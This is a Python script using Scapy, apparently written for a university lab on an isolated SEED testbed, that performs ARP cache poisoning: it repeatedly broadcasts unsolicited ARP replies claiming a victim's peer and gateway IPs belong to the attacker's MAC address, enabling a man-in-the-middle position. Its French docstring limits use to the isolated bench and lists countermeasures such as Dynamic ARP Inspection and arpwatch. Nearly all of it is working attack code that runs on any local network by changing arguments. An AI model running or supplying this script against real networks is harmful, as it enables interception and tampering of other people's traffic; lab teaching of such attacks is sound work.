#!/usr/bin/env python3
"""R2 scenario 2 - Usurpation ARP (ARP cache poisoning) sur le banc isole SEED.

A lancer UNIQUEMENT sur le banc isole (10.9.0.0/24 et 192.168.60.0/24 via
seed-router), jamais sur un systeme tiers ou de l'Universite d'Ottawa.

Scenario observe (resultats scenarios.docx, capture3.pcap) :
  - L'attaquant (seed-attacker, MAC 02:42:53:c8:5d:b9) diffuse en rafale des
    reponses ARP NON sollicitees (op=2) annoncant "10.9.0.11 is at <MAC att>"
    (et 10.9.0.1, la passerelle) vers l'adresse de diffusion ff:ff:ff:ff:ff:ff.
  - Sur hostA-10.9.0.5, "arp -n" montre alors 10.9.0.11 ET 10.9.0.1 pointant
    vers la MAC de l'attaquant : le cache est empoisonne, MITM possible.

Ce script reproduit ces reponses ARP op=2 non sollicitees. La MAC source est
celle de l'interface locale (get_if_hwaddr), donc la MAC de l'attaquant reel.
Arreter avec Ctrl+C ; relancer les victimes pour reconstruire un cache sain
(ou "arp -d <ip>" sur hostA).

Propriete supposee : la MAC annoncee pour une IP est authentique.
Evenement observe  : reponses ARP op=2 non sollicitees alterant le cache.
Contre-mesure      : Dynamic ARP Inspection + DHCP snooping, ARP statique, arpwatch.

Usage : r2_s2_usurpation_arp.py [iface] [ip_victime] [ip_usurpee ...]
  defaut : eth0  10.9.0.5  10.9.0.11 10.9.0.1
"""
import sys
import time

from scapy.all import ARP, Ether, get_if_hwaddr, sendp

args = sys.argv[1:]
iface = args[0] if len(args) >= 1 else "eth0"
victime = args[1] if len(args) >= 2 else "10.9.0.5"
usurpees = args[2:] if len(args) >= 3 else ["10.9.0.11", "10.9.0.1"]

DIFFUSION = "ff:ff:ff:ff:ff:ff"
mac_attaquant = get_if_hwaddr(iface)

print("[usurpation] interface {}, MAC attaquant {}".format(iface, mac_attaquant))
print("[usurpation] annonce op=2 : {} -> {} (vers victime {})".format(
    usurpees, mac_attaquant, victime))
print("[usurpation] Ctrl+C pour arreter d'empoisonner le cache.")

envoyees = 0
try:
    while True:
        for ip in usurpees:
            # Reponse ARP non sollicitee : "<ip> is at <MAC attaquant>"
            trame = (Ether(src=mac_attaquant, dst=DIFFUSION)
                     / ARP(op=2, psrc=ip, hwsrc=mac_attaquant,
                           pdst=victime, hwdst=DIFFUSION))
            sendp(trame, iface=iface, verbose=0)
            envoyees += 1
        time.sleep(2)
except KeyboardInterrupt:
    print("\n[usurpation] arret apres {} reponses ARP envoyees.".format(envoyees))
